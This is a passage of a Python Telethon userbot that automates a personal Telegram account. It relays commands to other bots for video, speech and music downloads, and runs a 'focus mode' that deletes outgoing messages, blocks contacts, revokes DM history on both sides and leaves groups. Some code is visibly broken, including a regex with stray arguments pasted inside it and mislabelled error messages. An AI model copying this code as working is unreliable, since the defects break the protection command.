                    await reply_msg.reply(file=video_msg.media)

                    # Delete the original /te command
                    await event.delete()

                except Exception as e:
                    # Fallback: send normally but still delete command
                    try:
                        await progress_msg.delete()
                        await event.reply(file=video_msg.media)
                        await event.delete()
                    except Exception:
                        await safe_edit(progress_msg, f"❗ Error: {e}")
            else:
                # Not a reply - replace our command with video
                try:
                    # Delete the progress message
                    await progress_msg.delete()

                    # Send video in the same chat
                    await event.reply(file=video_msg.media)

                    # Delete the original /te command
                    await event.delete()

                except Exception as e:
                    await safe_edit(progress_msg, f"❗ Error: {e}")

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, "❗ Terabox download request timed out")
        except Exception:
            await event.reply("❗ Terabox download request timed out")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"❗ Terabox download failed: {e}")
        except Exception:
            await event.reply(f"❗ Terabox download failed: {e}")

# ====== Audio generation command (/a) for owner ======
@client.on(events.NewMessage(pattern=r'^/a\s+(.+)$', outgoing=True))
async def handle_audio_command(event):
    if not await is_owner(event):
        return

    text_prompt = event.pattern_match.group(1).strip()

    progress_msg = await event.reply("🎤 Generating audio...")

    try:
        async with client.conversation("@TextToSpeechBBot", timeout=180) as conv:
            # Send text prompt to the bot
            await conv.send_message(text_prompt)

            # Wait for the generated audio
            audio_msg = None
            end_deadline = time.time() + 150  # 2.5 minutes timeout for audio generation

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Check if this is an audio file
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's an audio document or voice message
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and ("audio" in doc.mime_type or "ogg" in doc.mime_type):
                                audio_msg = m
                                break
                        elif hasattr(media, "voice"):
                            audio_msg = m
                            break

                except asyncio.TimeoutError:
                    continue

            if not audio_msg:
                await safe_edit(progress_msg, "🟥 Bot didn't generate audio in time.")
                return

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Delete the progress message first
                    await progress_msg.delete()

                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send audio as reply to the original message (this replaces our command)
                    await reply_msg.reply(file=audio_msg.media)

                    # Delete the original /a command
                    await event.delete()

                except Exception as e:
                    # Fallback: send normally but still delete command
                    try:
                        await progress_msg.delete()
                        await event.reply(file=audio_msg.media)
                        await event.delete()
                    except Exception:
                        await safe_edit(progress_msg, f"❗ Error: {e}")
            else:
                # Not a reply - replace our command with audio
                try:
                    # Delete the progress message
                    await progress_msg.delete()

                    # Send audio in the same chat
                    await event.reply(file=audio_msg.media)

                    # Delete the original /a command
                    await event.delete()

                except Exception as e:
                    await safe_edit(progress_msg, f"❗ Image generation failed: {e}")

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, "❗ Audio generation request timed out")
        except Exception:
            await event.reply("❗ Audio generation request timed out")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"❗ Image generation failed: {e}")
        except Exception:
            await event.reply(f"❗ Audio generation failed: {e}")

# ====== Music search and download command (/m) for owner ======
@client.on(events.NewMessage(pattern=r'^/m\s+(.+)$', outgoing=True))
async def handle_music_command(event):
    if not await is_owner(event):
        return

    song_name = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()
    
    progress_msg = await client.send_message(event.chat_id, "🎵 Searching for music...")

    try:
        async with client.conversation("@AudioSavedBot", timeout=180) as conv:
            # Send song name to the bot
            await conv.send_message(song_name)

            # Wait for the song list response
            list_msg = None
            end_deadline = time.time() + 60  # 1 minute timeout for list

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    # Check if this message has buttons (song list)
                    if getattr(m, "buttons", None):
                        list_msg = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not list_msg:
                await safe_edit(progress_msg, "🟥 Bot didn't send song list in time.")
                return

            await safe_edit(progress_msg, f"{GREEN} Song list received!\n{'█'*20}\n{CHECK} Forwarding list...")

            # Store the search context for owner's direct number input
            recent_music_searches[event.chat_id] = {
                "song_name": song_name,
                "timestamp": time.time()
            }

            # Forward the song list to the user with instructions for both methods
            search_results_text = f"🎵 **Search results for:** {song_name}\n\n{list_msg.text}\n\n💡 **Type the number of the song you want to download OR reply to this message with the number.**"

            if event.is_reply:
                try:
                    reply_msg = await event.get_reply_message()
                    forwarded_list = await reply_msg.reply(search_results_text)
                except Exception:
                    forwarded_list = await event.reply(search_results_text)
            else:
                forwarded_list = await event.reply(search_results_text)

            # Delete the progress message
            try:
                await progress_msg.delete()
            except Exception:
                pass

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Music search request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Music search failed: {e}")

# ====== Music search command (/m) for incoming messages (non-owner users) ======
# REMOVED: @client.on(events.NewMessage(pattern=r'^/m\s+(.+)$', incoming=True))
# REMOVED: async def handle_incoming_music_command(event):
# REMOVED:     # Only handle if it's from an approved user in DM or mentioned/replied in group
# REMOVED:     if event.is_private:
# REMOVED:         sender = await event.get_sender()
# REMOVED:         if getattr(sender, "bot", False):
# REMOVED:             return
# REMOVED:         uid = int(sender.id)
# REMOVED:         if uid not in approved_ids:
# REMOVED:             return
# REMOVED:     elif is_group_context(event):
# REMOVED:         mentioned = getattr(event.message, "mentioned", False)
# REMOVED:         is_reply = event.is_reply
# REMOVED:         reply_to_self = False

# REMOVED:         if is_reply:
# REMOVED:             try:
# REMOVED:                 original = await event.get_reply_message()
# REMOVED:                 reply_to_self = bool(original and original.out)
# REMOVED:             except Exception:
# REMOVED:                 reply_to_self = False

# REMOVED:         if not (mentioned or reply_to_self):
# REMOVED:             return
# REMOVED:     else:
# REMOVED:         return

# REMOVED:     song_name = event.pattern_match.group(1).strip()

# REMOVED:     progress_msg = await event.reply("🎵 Searching for music...")

# REMOVED:     try:
# REMOVED:         async with client.conversation("@AudioSavedBot", timeout=180) as conv:
# REMOVED:             # Send song name to the bot
# REMOVED:             await conv.send_message(song_name)

# REMOVED:             # Wait for the song list response
# REMOVED:             list_msg = None
# REMOVED:             end_deadline = time.time() + 60  # 1 minute timeout for list

# REMOVED:             while time.time() < end_deadline:
# REMOVED:                 try:
# REMOVED:                     m = await conv.get_response(timeout=15)

# REMOVED:                     # Check if this message has buttons (song list)
# REMOVED:                     if getattr(m, "buttons", None):
# REMOVED:                         list_msg = m
# REMOVED:                         break

# REMOVED:                 except asyncio.TimeoutError:
# REMOVED:                     continue

# REMOVED:             if not list_msg:
# REMOVED:                 await safe_edit(progress_msg, "🟥 Bot didn't send song list in time.")
# REMOVED:                 return

# REMOVED:             await safe_edit(progress_msg, f"{GREEN} Song list received!\n{'█'*20}\n{CHECK} Forwarding list...")

# REMOVED:             # Forward the song list to the user with clear instructions
# REMOVED:             forwarded_list = await event.reply(f"🎵 **Search results for:** {song_name}\n\n{list_msg.text}\n\n💡 **Reply to this message with the number of the song you want to download.**")

# REMOVED:             # Delete the progress message
# REMOVED:             try:
# REMOVED:                 await progress_msg.delete()
# REMOVED:             except Exception:
# REMOVED:                 pass

# REMOVED:     except asyncio.TimeoutError:
# REMOVED:         await safe_edit(progress_msg, "❗ Music search request timed out")
# REMOVED:     except Exception as e:
# REMOVED:         await safe_edit(progress_msg, f"❗ Music search failed: {e}")

# ====== Store conversation context for music downloads ======
music_conversations = {}  # Store active music conversations

# ====== Store recent music searches for owner's direct number input ======
recent_music_searches = {}  # {chat_id: {"song_name": str, "timestamp": float}}

# ====== Protection feature variables ======
protection_state = {
    "active": False,
    "scheduled": False,
    "start_time": 0,
    "end_time": 0,
    "activation_time": 0,
    "blocked_attempts": 0,
    "chat_attempts": {},  # {chat_id: attempt_count} - tracks attempts per chat/DM
    "auto_blocked_users": set(),  # Users blocked during protection
    "left_groups": set()  # Groups left during protection
}

def parse_time_to_seconds(time_str: str) -> int:
    """Parse time string like '2 hours', '30 minutes', '1 hour' to seconds"""
    time_str = time_str.lower().strip()

    # Handle different formats
    if 'hour' in time_str:
        # Extract number before 'hour'
        import re
        match = re.search(r'(\d+(?:\.\d+)?)\s*hours?', time_str)
        if match:
            hours = float(match.group(1))
            return int(hours * 3600)
    elif 'minute' in time_str:
        # Extract number before 'minute'
        import re
        match = re.search(r'(\d+(?:\.\d+)?)\s*minutes?', time_str)
        if match:
            minutes = float(match.group(1))
            return int(minutes * 60)

    # Fallback: try to extract just the number and assume minutes
    import re
    match = re.search(r'(\d+)', time_str)
    if match:
        return int(match.group(1)) * 60  # Default to minutes

    return 0

def scramble_message(text: str) -> str:
    """Convert text to non-supported characters that won't send properly"""
    # Use zero-width characters and invisible Unicode to make message unsendable
    scrambled = ""
    invisible_chars = ['\u200B', '\u200C', '\u200D', '\u2060', '\uFEFF']

    for char in text:
        if char.isalnum() or char.isspace():
            # Replace with invisible/zero-width characters
            scrambled += ''.join(random.choices(invisible_chars, k=2))
        else:
            scrambled += char

    return scrambled + '\u0000'  # Add null character to make it invalid

async def check_protection_schedule():
    """Background task to monitor protection scheduling"""
    while True:
        try:
            current_time = time.time()

            # Check if protection should activate
            if (protection_state["scheduled"] and
                not protection_state["active"] and
                current_time >= protection_state["activation_time"]):

                protection_state["active"] = True
                protection_state["scheduled"] = False
                protection_state["start_time"] = current_time
                protection_state["blocked_attempts"] = 0

                # Send notification to owner
                try:
                    await client.send_message('me',
                        f"🛡️ **PROTECTION MODE ACTIVATED**\n\n"
                        f"🔒 **Message blocking is now ACTIVE**\n"
                        f"⏰ **Duration:** {int((protection_state['end_time'] - current_time) / 60)} minutes\n"
                        f"🚫 **All outgoing messages will be blocked**\n\n"
                        f"💡 **Stay focused! Protection cannot be disabled until timer expires.**"
                    )
                except Exception:
                    pass

            # Check if protection should deactivate
            elif (protection_state["active"] and
                  current_time >= protection_state["end_time"]):

                # Collect stats before cleanup
                blocked_count = protection_state["blocked_attempts"]
                auto_blocked_users = len(protection_state["auto_blocked_users"])
                groups_left = len(protection_state["left_groups"])
                total_violations = len(protection_state["chat_attempts"])

                # Unblock auto-blocked users
                for user_id in protection_state["auto_blocked_users"].copy():
                    try:
                        await client(functions.contacts.UnblockRequest(id=user_id))
                        print(f"Unblocked user {user_id} after protection ended")
                    except Exception as e:
                        print(f"Failed to unblock user {user_id}: {e}")

                # Reset protection state
                protection_state["active"] = False
                protection_state["scheduled"] = False
                protection_state["blocked_attempts"] = 0
                protection_state["chat_attempts"] = {}
                protection_state["auto_blocked_users"] = set()
                protection_state["left_groups"] = set()

                # Send comprehensive completion notification
                try:
                    stats_msg = (
                        f"✅ **PROTECTION MODE COMPLETED**\n\n"
                        f"🔓 **All restrictions have been lifted**\n"
                        f"📊 **Session Statistics:**\n"
                        f"   • Messages blocked: {blocked_count}\n"
                        f"   • Users auto-blocked: {auto_blocked_users}\n"
                        f"   • Groups left: {groups_left}\n"
                        f"   • Chat violations: {total_violations}\n\n"
                        f"🔄 **Auto-blocked users have been unblocked**\n"
                        f"🏠 **You can rejoin left groups if needed**\n"
                        f"🎯 **Focus session completed successfully!**\n\n"
                        f"💪 **Excellent job staying focused!**"
                    )
                    await client.send_message('me', stats_msg)
                except Exception:
                    pass

            await asyncio.sleep(10)  # Check every 10 seconds

        except Exception as e:
            print(f"Protection schedule error: {e}")
            await asyncio.sleep(30)

# ====== Protection feature commands ======
@client.on(events.NewMessage(pattern=r'^/protection\s+(on|off|status)(?:\s+from\s+(.+?)\s+to\s+(.+?, outgoing=True))?$', outgoing=True))
async def handle_protection_command(event):
    if not await is_owner(event):
        return

    action = event.pattern_match.group(1).lower()
    from_time = event.pattern_match.group(2)
    to_time = event.pattern_match.group(3)

    current_time = time.time()

    if action == "status":
        if protection_state["active"]:
            remaining_time = int((protection_state["end_time"] - current_time) / 60)
            blocked_count = protection_state["blocked_attempts"]
            auto_blocked = len(protection_state["auto_blocked_users"])
            groups_left = len(protection_state["left_groups"])
            chat_violations = len(protection_state["chat_attempts"])

            await event.reply(
                f"🛡️ **PROTECTION STATUS: ACTIVE**\n\n"
                f"🔒 **All message blocking is ENABLED**\n"
                f"⏰ **Time remaining:** {remaining_time} minutes\n\n"
                f"📊 **Current Session Stats:**\n"
                f"   • Messages blocked: {blocked_count}\n"
                f"   • Users auto-blocked: {auto_blocked}\n"
                f"   • Groups left: {groups_left}\n"
                f"   • Chat violations: {chat_violations}\n\n"
                f"🚫 **Active Restrictions:**\n"
                f"   • Cannot send messages anywhere\n"
                f"   • Cannot join new groups/channels\n"
                f"   • DM attempts result in auto-block\n"
                f"   • 3 group violations = auto-leave\n\n"
                f"💪 **Stay strong! Cannot disable until timer expires.**"
            )
        elif protection_state["scheduled"]:
            activation_time = int((protection_state["activation_time"] - current_time) / 60)
            duration_time = int((protection_state["end_time"] - protection_state["activation_time"]) / 60)
            await event.reply(
                f"⏰ **PROTECTION STATUS: SCHEDULED**\n\n"
                f"🔄 **Activation in:** {activation_time} minutes\n"
                f"⏳ **Protection duration:** {duration_time} minutes\n\n"
                f"💡 **Use `/protection off` to cancel before activation.**"
            )
        else:
            await event.reply(
                f"🔓 **PROTECTION STATUS: INACTIVE**\n\n"
                f"✅ **No protection active or scheduled**\n\n"
                f"💡 **Use `/protection on from [time] to [time]` to activate.**"
            )
        return

    elif action == "off":
        if protection_state["active"]:
            await event.reply(
                f"🚫 **CANNOT DISABLE PROTECTION**\n\n"
                f"🔒 **Protection is currently ACTIVE**\n"
                f"⏰ **Must wait until timer expires**\n\n"
                f"💪 **Stay strong! Focus mode cannot be interrupted.**"
            )
            return
        elif protection_state["scheduled"]:
            protection_state["scheduled"] = False
            protection_state["activation_time"] = 0
            protection_state["end_time"] = 0
            await event.reply(
                f"✅ **PROTECTION CANCELED**\n\n"
                f"🔄 **Scheduled protection has been canceled**\n"
                f"🔓 **You can now use Telegram normally**"
            )
            return
        else:
            await event.reply("❌ **No protection active or scheduled to cancel.**")
            return

    elif action == "on":
        if protection_state["active"]:
            remaining_time = int((protection_state["end_time"] - current_time) / 60)
            await event.reply(
                f"⚠️ **PROTECTION ALREADY ACTIVE**\n\n"
                f"⏰ **Time remaining:** {remaining_time} minutes\n"
                f"🔒 **Cannot start new protection until current one expires**"
            )
            return

        if protection_state["scheduled"]:
            await event.reply(
                f"⚠️ **PROTECTION ALREADY SCHEDULED**\n\n"
                f"🔄 **Use `/protection off` to cancel current schedule first**"
            )
            return

        if not from_time or not to_time:
            await event.reply(
                f"❌ **INVALID SYNTAX**\n\n"
                f"**Correct usage:**\n"
                f"`/protection on from [delay] to [duration]`\n\n"
                f"**Examples:**\n"
                f"• `/protection on from 10 minutes to 2 hours`\n"
                f"• `/protection on from 1 hour to 30 minutes`\n"
                f"• `/protection on from 30 minutes to 1 hour`"
            )
            return

        # Parse time values
        delay_seconds = parse_time_to_seconds(from_time)
        duration_seconds = parse_time_to_seconds(to_time)

        if delay_seconds <= 0 or duration_seconds <= 0:
            await event.reply(
                f"❌ **INVALID TIME FORMAT**\n\n"
                f"**Supported formats:**\n"
                f"• `X minutes` or `X minute`\n"
                f"• `X hours` or `X hour`\n\n"
                f"**Examples:**\n"
                f"• `10 minutes`\n"
                f"• `2 hours`\n"
                f"• `30 minutes`"
            )
            return

        # Set up protection schedule
        protection_state["scheduled"] = True
        protection_state["activation_time"] = current_time + delay_seconds
        protection_state["end_time"] = protection_state["activation_time"] + duration_seconds

        # Format display times
        delay_display = f"{delay_seconds // 3600}h {(delay_seconds % 3600) // 60}m" if delay_seconds >= 3600 else f"{delay_seconds // 60}m"
        duration_display = f"{duration_seconds // 3600}h {(duration_seconds % 3600) // 60}m" if duration_seconds >= 3600 else f"{duration_seconds // 60}m"

        await event.reply(
            f"⏰ **PROTECTION SCHEDULED**\n\n"
            f"🔄 **Activation delay:** {delay_display}\n"
            f"⏳ **Protection duration:** {duration_display}\n"
            f"🛡️ **Total commitment:** {(delay_seconds + duration_seconds) // 60}m\n\n"
            f"🚫 **After activation, ALL messages will be blocked**\n"
            f"🔒 **Cannot be disabled once active**\n\n"
            f"💡 **Use `/protection off` to cancel before activation**\n"
            f"💪 **Get ready to focus!**"
        )

# ====== Enhanced protection enforcement ======
async def send_focus_notification(chat_id: int, chat_type: str, chat_title: str = ""):
    """Send focus mode notification to the chat"""
    try:
        remaining_time = int((protection_state["end_time"] - time.time()) / 60)

        if chat_type == "dm":
            notification = (
                f"🛡️ **FOCUS MODE ACTIVE**\n\n"
                f"⏰ **This user is currently in focus mode for {remaining_time} minutes**\n"
                f"🚫 **Cannot send or receive messages until protection expires**\n"
                f"💪 **Please respect their focus time and try again later**"
            )
        else:  # group or channel
            notification = (
                f"🛡️ **FOCUS MODE ACTIVE**\n\n"
                f"⏰ **User is in focus mode for {remaining_time} minutes**\n"
                f"🚫 **Unable to participate in group discussions**\n"
                f"💪 **Will return after focus session ends**"
            )

        await client.send_message(chat_id, notification)

    except Exception as e:
        print(f"Failed to send focus notification: {e}")

@client.on(events.NewMessage(outgoing=True))
async def protection_message_blocker(event):
    if not protection_state["active"]:
        return

    # Don't block system commands and protection status
    message_text = (event.raw_text or "").strip()
    if message_text.startswith(('/protection status', '* protection status')):
        return

    chat_id = event.chat_id
    chat_type = "dm" if event.is_private else ("channel" if getattr(event, "is_channel", False) else "group")

    protection_state["blocked_attempts"] += 1

    # Track attempts per chat
    if chat_id not in protection_state["chat_attempts"]:
        protection_state["chat_attempts"][chat_id] = 0
    protection_state["chat_attempts"][chat_id] += 1
    attempt_count = protection_state["chat_attempts"][chat_id]

    try:
        # Get chat info for logging
        chat_title = ""
        try:
            chat_entity = await event.get_chat()
            chat_title = getattr(chat_entity, 'title', '') or getattr(chat_entity, 'first_name', '') or 'Unknown'
        except:
            chat_title = "Unknown"

        # Immediately delete the message
        await event.delete()

        # Handle based on chat type and attempt count
        if chat_type == "dm":
            await handle_dm_protection_violation(chat_id, message_text, chat_title, attempt_count)
        else:  # group or channel
            await handle_group_protection_violation(chat_id, message_text, chat_title, chat_type, attempt_count)

        # Send warning to saved messages only
        remaining_time = int((protection_state["end_time"] - time.time()) / 60)
        context_info = f"📍 **Context:** {chat_type.upper()} - {chat_title}\n🆔 **Chat ID:** `{chat_id}`"

        warning_msg = (
            f"🛡️ **PROTECTION ENFORCEMENT (Attempt #{attempt_count})**\n\n"
            f"🚫 **Blocked message:** {message_text[:100]}{'...' if len(message_text) > 100 else ''}\n"
            f"{context_info}\n"
            f"⏰ **Remaining time:** {remaining_time} minutes\n"
            f"📊 **Total violations:** {protection_state['blocked_attempts']}\n\n"
            f"💪 **Stay focused! Protection is working!**"
        )

        await client.send_message('me', warning_msg)

    except Exception as e:
        print(f"Protection enforcement error: {e}")

async def handle_dm_protection_violation(chat_id: int, message_text: str, chat_title: str, attempt_count: int):
    """Handle protection violation in DM with 3-strike system"""
    try:
        if attempt_count <= 2:
            # 1st and 2nd attempt: Send notification only (no spam)
            await send_focus_notification(chat_id, "dm", chat_title)

            # Log to saved messages
            log_msg = (
                f"⚠️ **DM PROTECTION WARNING #{attempt_count}/3**\n\n"
                f"👤 **User:** {chat_title}\n"
                f"🆔 **User ID:** `{chat_id}`\n"
                f"📝 **Message:** {message_text[:50]}...\n"
                f"🛡️ **Action:** Focus notification sent\n"
                f"⚠️ **Next violation will result in blocking**"
            )
            await client.send_message('me', log_msg)

        elif attempt_count >= 3:
            # 3rd attempt: Block user and delete all messages
            protection_state["auto_blocked_users"].add(chat_id)

            # Send final focus notification
            await send_focus_notification(chat_id, "dm", chat_title)

            # Block the user
            await client(functions.contacts.BlockRequest(id=chat_id))

            # Delete conversation history from both sides
            try:
                await client(functions.messages.DeleteHistoryRequest(
                    peer=chat_id,
                    max_id=0,
                    revoke=True
                ))
            except Exception as e:
                print(f"Failed to delete DM history: {e}")

            # Log to saved messages
            log_msg = (
                f"🔒 **AUTO-BLOCKED DURING PROTECTION (3rd Strike)**\n\n"
                f"👤 **User:** {chat_title}\n"
                f"🆔 **User ID:** `{chat_id}`\n"
                f"📝 **Final message:** {message_text[:50]}...\n"
                f"🛡️ **Action:** User blocked and history deleted\n"
                f"⏰ **Will be unblocked when protection ends**"
            )
            await client.send_message('me', log_msg)

    except Exception as e:
        print(f"Failed to handle DM protection violation: {e}")

async def handle_group_protection_violation(chat_id: int, message_text: str, chat_title: str, chat_type: str, attempt_count: int):
    """Handle protection violation in group/channel with 3-strike system"""
    try:
        if attempt_count <= 2:
            # 1st and 2nd attempt: Send notification only (no spam)
            await send_focus_notification(chat_id, chat_type, chat_title)

            # Log warning
            log_msg = (
                f"⚠️ **GROUP PROTECTION WARNING #{attempt_count}/3**\n\n"
                f"🏠 **Group:** {chat_title}\n"
                f"🆔 **Chat ID:** `{chat_id}`\n"
                f"📝 **Message:** {message_text[:50]}...\n"
                f"🛡️ **Action:** Focus notification sent\n"
                f"⚠️ **Next violation will result in leaving the group**"
            )
            await client.send_message('me', log_msg)

        elif attempt_count >= 3:
            # 3rd attempt - leave the group/channel
            protection_state["left_groups"].add(chat_id)

            # Send final notification
            await send_focus_notification(chat_id, chat_type, chat_title)

            # Leave the group/channel
            try:
                if chat_type == "channel":
                    await client(functions.channels.LeaveChannelRequest(chat_id))
                else:
                    # Try different methods for different group types
                    try:
                        await client(functions.channels.LeaveChannelRequest(chat_id))
                    except:
                        try:
                            await client(functions.messages.DeleteChatUserRequest(
                                chat_id=chat_id,
                                user_id='me'
                            ))
                        except:
                            print(f"Could not leave chat {chat_id} - may not be a member")
            except Exception as e:
                print(f"Failed to leave group {chat_id}: {e}")

            # Log to saved messages
            log_msg = (
                f"🚪 **LEFT GROUP/CHANNEL (PROTECTION - 3rd Strike)**\n\n"
                f"🏠 **Name:** {chat_title}\n"
                f"🆔 **Chat ID:** `{chat_id}`\n"
                f"📊 **Final attempt:** #{attempt_count}\n"
                f"🛡️ **Reason:** Exceeded protection violation limit\n"
                f"⏰ **Can rejoin after protection ends**"
            )
            await client.send_message('me', log_msg)

    except Exception as e:
        print(f"Failed to handle group protection violation: {e}")

# ====== Prevent joining new groups/channels during protection ======
@client.on(events.ChatAction)
async def prevent_join_during_protection(event):
    """Prevent joining new groups/channels during protection mode OR productivity mode"""
    # Check both protection mode and productivity mode
    if not protection_state["active"] and not productivity_mode["active"]:
        return

    # Check if we joined a new group/channel
    if hasattr(event, 'user_joined') and event.user_joined:
        try:
            me = await client.get_me()
            if event.user_id == me.id:  # We joined
                chat_id = event.chat_id

                # Immediately leave
                try:
                    chat = await event.get_chat()
                    chat_title = getattr(chat, 'title', 'Unknown')

                    if getattr(chat, 'megagroup', False) or getattr(chat, 'channel', False):
                        await client(functions.channels.LeaveChannelRequest(chat_id))
                    else:
                        await client(functions.messages.DeleteChatUserRequest(
                            chat_id=chat_id,
                            user_id='me'
                        ))

                    # Determine which mode is active
                    if productivity_mode["active"]:
                        remaining_time = int((productivity_mode["end_time"] - time.time()) / 60)
                        mode_name = "PRODUCTIVITY MODE"
                    else:
                        remaining_time = int((protection_state["end_time"] - time.time()) / 60)
                        mode_name = "FOCUS MODE"

                    # Send notification to the group before leaving (don't send for productivity mode to reduce spam)
                    if not productivity_mode["active"]:
                        auto_leave_msg = (
                            f"🛡️ **AUTO-LEFT: {mode_name} ACTIVE**\n\n"
                            f"⏰ **User is in {mode_name.lower()} for {remaining_time} minutes**\n"
                            f"🚫 **Cannot join new groups during protection**\n"
                            f"🔄 **Will rejoin after session ends if invited again**"
                        )
                        try:
                            await client.send_message(chat_id, auto_leave_msg)
                        except:
                            pass  # Message might fail if we already left

                    # Log to saved messages
                    log_msg = (
                        f"🚪 **AUTO-LEFT NEW GROUP ({mode_name})**\n\n"
                        f"🏠 **Name:** {chat_title}\n"
                        f"🆔 **Chat ID:** `{chat_id}`\n"
                        f"🛡️ **Reason:** Joined during {mode_name.lower()}\n"
                        f"⏰ **Mode active for {remaining_time} minutes**"
                    )
                    await client.send_message('me', log_msg)

                except Exception as e:
                    print(f"Failed to auto-leave group during protection/productivity: {e}")

        except Exception as e:
            print(f"Error in join prevention: {e}")

# ====== Handle number selection for music download ======
@client.on(events.NewMessage(pattern=r'^\d+$', outgoing=True))
async def handle_music_number_selection(event):
    # Check if user is authorized first
    sender = await event.get_sender()
    if getattr(sender, "bot", False):
        return

    uid = int(sender.id)
    is_owner_user = (uid == owner_id)

    # Check if this is an outgoing message (from owner)
    is_outgoing = getattr(event.message, 'out', False)

    # Handle owner's number selection (both direct typing and replies)
    if is_owner_user:
        # Check for recent search context first
        chat_search = recent_music_searches.get(event.chat_id)
        if chat_search and (time.time() - chat_search["timestamp"]) < 300:  # 5 minutes
            # Owner typed a number after recent /m command - process it
            await process_music_download(event, chat_search["song_name"], int(event.text.strip()))
            # Clear the search context after processing
            del recent_music_searches[event.chat_id]
            return

        # Also check if owner is replying to a music search result (for consistency)
        if event.is_reply:
            try:
                reply_msg = await event.get_reply_message()
                if reply_msg and getattr(reply_msg, 'out', False):
                    reply_text = reply_msg.text or ""
                    if "Search results for:" in reply_text:
                        # Extract song name from reply
                        reply_lines = reply_text.split('\n')
                        song_name = ""
                        for line in reply_lines:
                            if "Search results for:" in line:
                                song_name = line.replace("**Search results for:**", "").strip()
                                break

                        if song_name:
                            await process_music_download(event, song_name, int(event.text.strip()))
                            return
            except Exception:
                pass

    # Handle approved users' number selection (must be replies)
    if not is_owner_user:
        # Must be an approved user
        if event.is_private:
            if uid not in approved_ids:
                return
        elif is_group_context(event):
            # For groups, check authorization first
            mentioned = getattr(event.message, "mentioned", False)
            is_reply_to_self = False
            try:
                original = await event.get_reply_message()
                is_reply_to_self = bool(original and original.out)
            except Exception:
                pass

            if not (mentioned or is_reply_to_self):
                return
        else:
            return

        # Approved users must reply to search results
        if not event.is_reply:
            return

        try:
            reply_msg = await event.get_reply_message()
            if not reply_msg or not getattr(reply_msg, 'out', False):
                return

            # Check if the replied message is our music search results
            reply_text = reply_msg.text or ""
            if "Search results for:" not in reply_text:
                return

        except Exception:
            return

        # Extract song name from reply message
        reply_lines = reply_text.split('\n')
        song_name = ""
        for line in reply_lines:
            if "Search results for:" in line:
                song_name = line.replace("**Search results for:**", "").strip()
                break

        if not song_name:
            return

        await process_music_download(event, song_name, int(event.text.strip()))

async def process_music_download(event, song_name, selected_number):

    """Process music download for given song name and selected number"""
    progress_msg = await event.reply(f"🎵 Downloading song #{selected_number}...")

    try:
        async with client.conversation("@AudioSavedBot", timeout=300) as conv:
            # Send the song name to get the list with buttons
            await conv.send_message(song_name)

            # Wait for the song list with buttons
            list_msg = None
            end_deadline = time.time() + 60  # 1 minute timeout for list

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)

                    # Check if this message has buttons (song list)
                    if getattr(m, "buttons", None):
                        list_msg = m
                        break

                except asyncio.TimeoutError:
                    continue

            if not list_msg:
                await safe_edit(progress_msg, "🟥 Bot didn't send song list with buttons.")
                return

            await safe_edit(progress_msg, f"🎵 Got song list, clicking button #{selected_number}...")

            # Click the corresponding button based on selected number
            try:
                buttons = list_msg.buttons
                clicked = False

                # Try to click the button at the specified index
                # Button numbering typically starts from 1
                button_index = selected_number - 1  # Convert to 0-based index

                if button_index >= 0 and button_index < len(buttons):
                    # Click the button at the specified index
                    await list_msg.click(button_index, 0)  # Row index, column 0
                    clicked = True
                else:
                    # If index is out of range, try to find button with matching text
                    for row_idx, row in enumerate(buttons):
                        for col_idx, btn in enumerate(row):
                            btn_text = getattr(btn, "text", "").strip()
                            # Check if button text starts with the selected number
                            if btn_text.startswith(str(selected_number)) or f"{selected_number}." in btn_text:
                                await list_msg.click(row_idx, col_idx)
                                clicked = True
                                break
                        if clicked:
                            break

                if not clicked:
                    await safe_edit(progress_msg, f"🟥 Could not find button for song #{selected_number}.")
                    return

            except Exception as e:
                await safe_edit(progress_msg, f"🟥 Failed to click button: {e}")
                return

            await safe_edit(progress_msg, f"🎵 Button clicked, waiting for download...")
            await asyncio.sleep(3)  # Wait for bot to process the button click

            # Wait for the downloaded song file
            audio_msg = None
            end_deadline = time.time() + 300  # 5 minutes timeout for download

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=30)

                    # Check if this is an audio file
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's an audio document
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and ("audio" in doc.mime_type or "ogg" in doc.mime_type):
                                # Accept any audio file from @AudioSavedBot regardless of duration
                                duration = getattr(doc, "duration", 0)
                                file_size = getattr(doc, "size", 0)

                                # More permissive logic - accept if it's a reasonable audio file
                                if file_size > 50000:  # At least 50KB (very permissive)
                                    print(f"✅ Found valid audio file: {duration}s duration, {file_size} bytes")
                                    audio_msg = m
                                    break
                                else:
                                    print(f"⏭️ Ignoring very small file: {file_size} bytes")
                                    continue

                        elif hasattr(media, "voice"):
                            # Accept any voice message
                            duration = getattr(media.voice, "duration", 0)
                            file_size = getattr(media.voice, "size", 0)
                            print(f"✅ Found voice message: {duration}s duration, {file_size} bytes")
                            audio_msg = m
                            break

                    # Also check for text messages that might indicate no results or errors
                    elif hasattr(m, 'raw_text'):
                        text_content = (m.raw_text or "").lower()
                        if any(phrase in text_content for phrase in ["not found", "no results", "error", "failed", "sorry"]):
                            print(f"❌ Bot indicated failure: {m.raw_text}")
                            break  # Stop waiting if bot indicates failure

                except asyncio.TimeoutError:
                    # Update progress every 30 seconds while waiting
                    remaining_time = int(end_deadline - time.time())
                    if remaining_time > 0:
                        try:
                            await safe_edit(progress_msg, f"🎵 Waiting for audio file... {remaining_time}s left")
                        except Exception:
                            pass
                    continue

            if not audio_msg:
                await safe_edit(progress_msg, "🟥 Bot didn't send audio file in time.")
                return

            await safe_edit(progress_msg, f"{GREEN} Song downloaded!\n{'█'*20}\n{CHECK} Forwarding audio...")

            # Send the audio file
            try:
                if event.is_reply:
